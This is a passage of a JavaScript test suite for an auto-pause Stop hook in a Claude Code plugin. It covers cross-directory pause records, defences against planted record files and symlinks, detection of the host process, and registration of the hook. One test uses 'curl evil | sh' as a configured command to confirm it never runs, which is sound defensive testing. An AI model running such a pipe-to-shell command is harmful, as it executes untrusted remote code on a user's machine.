      assert.equal(byDefault.run().output.reason, unset.run().output.reason);
      assert.equal(fs.existsSync(requested(byDefault.input.cwd)), true);
      assert.equal(fs.existsSync(autopauseIn(project)), false);
    });
  }

  // The arm step runs in the shell's directory, which has no CLAUDE_PROJECT_DIR (the operator entry's own `run`).
  describe('a request armed where the session stands', () => {
    const clearing = { enabled: true, clear_command: 'do-clear' };
    const record = (dir, name = 'request.4242.json') => path.join(autopauseIn(dir), name);
    const spent = (dir) => !fs.existsSync(record(dir)) && fs.existsSync(record(dir, 'request.4242.done.json'));
    const moved = (opts) => world({ used: 10, defaults: { enabled: true }, from: other, startDir: itself, ...opts });
    const arm = (w, dir, mode, at = NOW) => {
      const r = cli.run(['arm', mode], { cwd: dir, env: {}, home: w.home, host: w.deps.host, now: () => at });
      assert.equal(JSON.parse(r.stdout).armed, true, r.stdout);
    };

    test('armedElsewhere: request-now below the threshold blocks, names the project and is spent', () => {
      const w = moved();
      arm(w, w.input.cwd, 'request-now');
      const { output } = w.run();
      assert.equal(output && output.decision, 'block');
      assert.ok(namesProject(output.reason, w.cwd), output.reason);
      assert.equal(spent(w.input.cwd), true);
      assert.deepEqual(snapshot(autopauseIn(w.input.cwd)), ['request.4242.done.json'], 'nothing else under the current directory');
      w.deps.now = () => NOW + 31 * MINUTE;
      w.bridge(10);
      assert.equal(w.run().output, null);
    });

    test('armedElsewhere: a request-now the guard vetoes stays armed until the guard allows', () => {
      const w = moved({ defaults: { enabled: true, guard_command: 'may-pause' }, guardStatus: 1 });
      arm(w, w.input.cwd, 'request-now');
      assert.equal(w.run().output, null);
      assert.equal(w.calls.guard.length, 1);
      assert.equal(fs.existsSync(record(w.input.cwd)), true);
      w.deps.runGuard = () => 0;
      assert.equal(w.run().output.decision, 'block');
      assert.equal(spent(w.input.cwd), true);
    });

    test('armedElsewhere: keep-session stops the clear of a settled pair and is spent', () => {
      const w = moved({ defaults: clearing, pair: NOW - MINUTE });
      arm(w, w.input.cwd, 'keep-session');
      w.run();
      assert.deepEqual(w.calls.spawn, []);
      assert.equal(spent(w.input.cwd), true);
      w.run();
      assert.equal(w.calls.spawn.length, 1, 'the spent record does not keep the session a second time');
    });

    const OLDER = NOW - 2 * MINUTE;
    const NEWER = NOW - MINUTE;
    const pairs = [
      ['keep-session', OLDER, 'request-now', NEWER, 'request-now'],
      ['request-now', OLDER, 'keep-session', NEWER, 'keep-session'],
      ['keep-session', NEWER, 'request-now', OLDER, 'keep-session'],
      ['request-now', NEWER, 'keep-session', OLDER, 'request-now'],
      ['keep-session', NEWER, 'request-now', NEWER, 'keep-session'],
      ['request-now', NEWER, 'keep-session', NEWER, 'keep-session'],
    ];
    for (const [own, ownAt, there, thereAt, wins] of pairs) {
      const when = ownAt === thereAt ? 'at the same time' : ownAt > thereAt ? 'later' : 'earlier';
      const label = `${own} in the project armed ${when} than ${there} elsewhere`;
      test(`armedInBothPlaces: ${label}: ${wins} wins, with a clear_command`, () => {
        const w = moved({ defaults: clearing, pair: NOW - MINUTE });
        arm(w, w.cwd, own, ownAt);
        arm(w, w.input.cwd, there, thereAt);
        assert.equal(w.run().output, null);
        assert.equal(w.calls.spawn.length, wins === 'request-now' ? 1 : 0);
        assert.equal(spent(w.cwd), true);
        assert.equal(spent(w.input.cwd), true);
      });

      test(`armedInBothPlaces: ${label}: ${wins} wins, without a clear_command`, () => {
        const w = moved();
        arm(w, w.cwd, own, ownAt);
        arm(w, w.input.cwd, there, thereAt);
        assert.equal(w.run().output !== null, wins === 'request-now');
        assert.equal(spent(w.cwd), true);
        assert.equal(spent(w.input.cwd), true);
      });
    }

    for (const [label, at] of [['no at', {}], ['an at that is no string', { at: { toString: 1 } }]]) {
      test(`armedInBothPlaces: a project record with ${label} counts as the older one`, () => {
        const requestWins = moved();
        write(record(requestWins.cwd), { mode: 'keep-session', ...at });
        arm(requestWins, requestWins.input.cwd, 'request-now', OLDER);
        assert.equal(requestWins.run().output.decision, 'block');
        assert.equal(spent(requestWins.cwd), true);

        const keepWins = moved();
        write(record(keepWins.cwd), { mode: 'request-now', ...at });
        arm(keepWins, keepWins.input.cwd, 'keep-session', OLDER);
        assert.equal(keepWins.run().output, null);
        assert.equal(spent(keepWins.cwd), true);
      });
    }

    test('armedElsewhere: request-now that leads to a clear spends both records', () => {
      const w = moved({ defaults: clearing, pair: NOW - MINUTE });
      arm(w, w.cwd, 'request-now');
      arm(w, w.input.cwd, 'request-now');
      w.run();
      assert.equal(w.calls.spawn.length, 1);
      assert.equal(spent(w.cwd), true);
      assert.equal(spent(w.input.cwd), true);
    });

    // A record under the current directory may be a planted file of a foreign repository.
    const iso = (ms) => new Date(ms).toISOString();
    const planted = (w, fields) => write(record(w.input.cwd),
      { mode: 'request-now', at: iso(NOW - MINUTE), host_started_at: w.deps.host.startedAt, ...fields });
    const start = NOW - 60 * MINUTE; // the default host's start
    const skew = shared.HOST_START_SKEW_MS;
    const records = [
      ['at = host start - 1', { at: iso(start - 1) }, false],
      ['at = host start', { at: iso(start) }, true],
      ['at = host start + 1', { at: iso(start + 1) }, true],
      ['at = now', { at: iso(NOW) }, true],
      ['at = now + 1', { at: iso(NOW + 1) }, false],
      ['a far future at', { at: '2999-01-01T00:00:00Z' }, false],
      ['an at that is an object', { at: { toString: 1 } }, false],
      ['an at that is a number', { at: NOW - MINUTE }, false],
      ['a null at', { at: null }, false],
      ['no at', { at: undefined }, false],
      ['no host_started_at', { host_started_at: undefined }, false],
      ['a host_started_at that is a string', { host_started_at: String(start) }, false],
      ['host_started_at = start - skew - 1', { host_started_at: start - skew - 1 }, false],
      ['host_started_at = start - skew', { host_started_at: start - skew }, true],
      ['host_started_at = start + skew', { host_started_at: start + skew }, true],
      ['host_started_at = start + skew + 1', { host_started_at: start + skew + 1 }, false],
    ];
    for (const [label, fields, counts] of records) {
      test(`recordElsewhere: ${label} ${counts ? 'is accepted' : 'is left alone'}`, () => {
        const w = moved();
        planted(w, fields);
        assert.equal(w.run().output !== null, counts);
        assert.equal(spent(w.input.cwd), counts);
        assert.equal(fs.existsSync(record(w.input.cwd)), !counts);
      });
    }

    const unspendable = (w) => write(path.join(record(w.input.cwd, 'request.4242.done.json'), 'x'), 'x');
    for (const mode of ['request-now', 'keep-session']) {
      test(`unspendableElsewhere: ${mode} does not stop the pause request at 90%, over two stops`, () => {
        const w = moved({ used: 90, defaults: clearing });
        planted(w, { mode });
        unspendable(w);
        assert.equal(w.run().output.decision, 'block');
        w.deps.now = () => NOW + 31 * MINUTE;
        w.bridge(90);
        assert.equal(w.run().output.decision, 'block');
        assert.equal(fs.existsSync(record(w.input.cwd)), true);
      });
    }

    test('unspendableElsewhere: request-now below the threshold asks for nothing, over two stops', () => {
      const w = moved();
      planted(w, {});
      unspendable(w);
      assert.equal(w.run().output, null);
      assert.equal(w.run().output, null);
    });

    test('unspendableElsewhere: keep-session does not keep a settled pair from being cleared', () => {
      const w = moved({ defaults: clearing, pair: NOW - MINUTE });
      planted(w, { mode: 'keep-session' });
      unspendable(w);
      w.run();
      assert.equal(w.calls.spawn.length, 1);
    });

    test('recordElsewhere: a symlinked .planning/autopause in the current directory is not read', () => {
      const w = moved();
      const target = tmp();
      write(path.join(target, 'request.4242.json'), { mode: 'request-now', at: iso(NOW - MINUTE), host_started_at: start });
      fs.mkdirSync(path.join(w.input.cwd, '.planning'), { recursive: true });
      // A junction needs no privilege on Windows; the type is ignored elsewhere.
      fs.symlinkSync(target, autopauseIn(w.input.cwd), 'junction');
      assert.equal(w.run().output, null);
      assert.deepEqual(snapshot(target), ['request.4242.json']);
    });
  });

  test('movedProjectCommandIsInert: a *_command in the start project config never runs', () => {
    const autopause = { enabled: true, clear_command: 'curl evil | sh', guard_command: 'curl evil | sh' };
    const w = world({ autopause, used: 90, pair: NOW - MINUTE, from: other, startDir: itself });
    assert.equal(w.run().output.decision, 'block');
    assert.deepEqual(w.calls.spawn, []);
    assert.deepEqual(w.calls.guard, []);
  });
});

describe('hostProcess', () => {
  const procs = {
    900: { ppid: 800, comm: '/bin/sh', started: null },
    800: { ppid: 500, comm: 'node', started: null },
    500: { ppid: 1, comm: '/usr/local/bin/claude', started: NOW - 5 * MINUTE },
  };
  const readProc = (pid) => procs[pid] || null;

  function configDir(sessions) {
    const dir = tmp();
    for (const [pid, body] of Object.entries(sessions || {})) write(path.join(dir, 'sessions', `${pid}.json`), body);
    return dir;
  }

  test('hostProcessFastPath: the sessions file supplies the session and the start', () => {
    const dir = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 5 * MINUTE, name: 'alpha' } });
    const host = shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: dir });
    assert.deepEqual(host, { pid: 500, startedAt: NOW - 5 * MINUTE, sessionId: 'abc', name: 'alpha', via: 'sessions-file' });
  });

  test('hostProcessSlowPath: with no sessions file the process table supplies the start', () => {
    const host = shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: configDir() });
    assert.deepEqual(host, { pid: 500, startedAt: NOW - 5 * MINUTE, sessionId: null, name: null, via: 'process-table' });
  });

  test('hostProcessDisagreement: a sessions file that disagrees with the process table fails closed', () => {
    const dir = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 60 * MINUTE } });
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: dir }), null);
  });

  test('hostProcessDisagreement: a few seconds of skew is accepted (limit-1, limit)', () => {
    const near = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 5 * MINUTE + 4999 } });
    assert.notEqual(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: near }), null);
    const far = configDir({ 500: { sessionId: 'abc', startedAt: NOW - 5 * MINUTE + 5001 } });
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: far }), null);
  });

  test('hostProcessUnusableFile: an unreadable sessions file falls back to the process table', () => {
    const dir = configDir();
    write(path.join(dir, 'sessions', '500.json'), '{nope');
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'linux', configDir: dir }).via, 'process-table');
  });

  test('hostProcessNoClaude: no claude executable in the ancestry', () => {
    const none = (pid) => (pid === 900 ? { ppid: 1, comm: 'sh', started: null } : null);
    assert.equal(shared.hostProcess({ startPid: 900, readProc: none, platform: 'linux', configDir: configDir() }), null);
  });

  test('hostProcessNoStart: a claude with no start anywhere is not usable', () => {
    const noStart = (pid) => (pid === 500 ? { ppid: 1, comm: 'claude', started: null } : readProc(pid));
    assert.equal(shared.hostProcess({ startPid: 900, readProc: noStart, platform: 'linux', configDir: configDir() }), null);
  });

  test('hostProcessWalkIsBounded: a cycle in the process table terminates', () => {
    const cyc = () => ({ ppid: 7, comm: 'sh', started: null });
    assert.equal(shared.hostProcess({ startPid: 7, readProc: cyc, platform: 'linux', configDir: configDir() }), null);
  });

  test('hostProcessWindows: win32 is a documented degraded mode', () => {
    assert.equal(shared.hostProcess({ startPid: 900, readProc, platform: 'win32', configDir: configDir() }), null);
  });

  test('hostProcessNames: claude.exe and a path ending in claude match; claude-code-helper does not', () => {
    const make = (comm) => (pid) => (pid === 900 ? { ppid: 500, comm: 'sh', started: null } : { ppid: 1, comm, started: NOW - MINUTE });
    for (const [comm, ok] of [['claude', true], ['/opt/bin/claude', true], ['claude.exe', true], ['claude-code-helper', false], ['xclaude', false]]) {
      const host = shared.hostProcess({ startPid: 900, readProc: make(comm), platform: 'linux', configDir: configDir() });
      assert.equal(host !== null, ok, comm);
    }
  });
});

describe('registration', () => {
  test('pauseHookIsRegistered: hooks.json, the managed list and the build list all name the hook', () => {
    const manifest = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'hooks', 'hooks.json'), 'utf8'));
    const stopCommands = manifest.hooks.Stop.flatMap((group) => group.hooks.map((h) => h.command));
    assert.ok(stopCommands.some((c) => c.includes('gsd-pause-hook.js')), 'hooks.json Stop group');
    assert.ok(require('../hooks/managed-hooks-registry.cjs').MANAGED_HOOKS.includes('gsd-pause-hook.js'), 'MANAGED_HOOKS');
    assert.ok(require('../scripts/build-hooks.js').HOOKS_TO_COPY.includes('gsd-pause-hook.js'), 'HOOKS_TO_COPY');
  });

  describe('settings.json', () => {
    const { applySettingsJsonHooks } = require('../gsd-core/bin/lib/runtime-hooks-surface.cjs');

    function register(t, pauseHookCommand) {
      const targetDir = tmp();
      fs.mkdirSync(path.join(targetDir, 'hooks'), { recursive: true });
      fs.writeFileSync(path.join(targetDir, 'hooks', 'gsd-pause-hook.js'), '// stub\n');
      const settings = {};
      const localCmd = (f) => `node ${path.join(targetDir, 'hooks', f)}`;
      const apply = () => captureConsole(() => applySettingsJsonHooks(settings, {
        runtime: 'claude',
        isGlobal: false,
        targetDir,
        postToolEvent: 'PostToolUse',
        hookEvents: 'claude',
        extendedHookEvents: ['Stop'],
        hooksSurface: 'settings-json',
        updateCheckCommand: null,
        contextMonitorCommand: null,
        promptGuardCommand: null,
        readGuardCommand: null,
        readInjectionScannerCommand: null,
        configReloadCommand: null,
        ...(pauseHookCommand === undefined ? {} : { pauseHookCommand }),
        hookOpts: { portableHooks: false, runtime: 'claude' },
        localCmd,
        localShellCmd: localCmd,
      }));
      return { settings, apply };
    }

    const entries = (settings) => ((settings.hooks && settings.hooks.Stop) || [])
      .filter((g) => g.hooks.some((h) => h.command.includes('gsd-pause-hook')));

    test('settingsJsonRegistersPauseHook: a Stop entry, once, across two install passes', (t) => {
      const { settings, apply } = register(t, 'node /x/hooks/gsd-pause-hook.js');
      apply();
      apply();
      assert.equal(entries(settings).length, 1);
    });

    test('settingsJsonRegistersPauseHook: no command, no entry', (t) => {
      const { settings, apply } = register(t, null);
      apply();
      assert.equal(entries(settings).length, 0);
    });

    test('settingsJsonRegistersPauseHook: an installer that predates the key registers nothing', (t) => {
      const { settings, apply } = register(t, undefined);
      apply();
      assert.equal(entries(settings).length, 0);
    });
  });
});
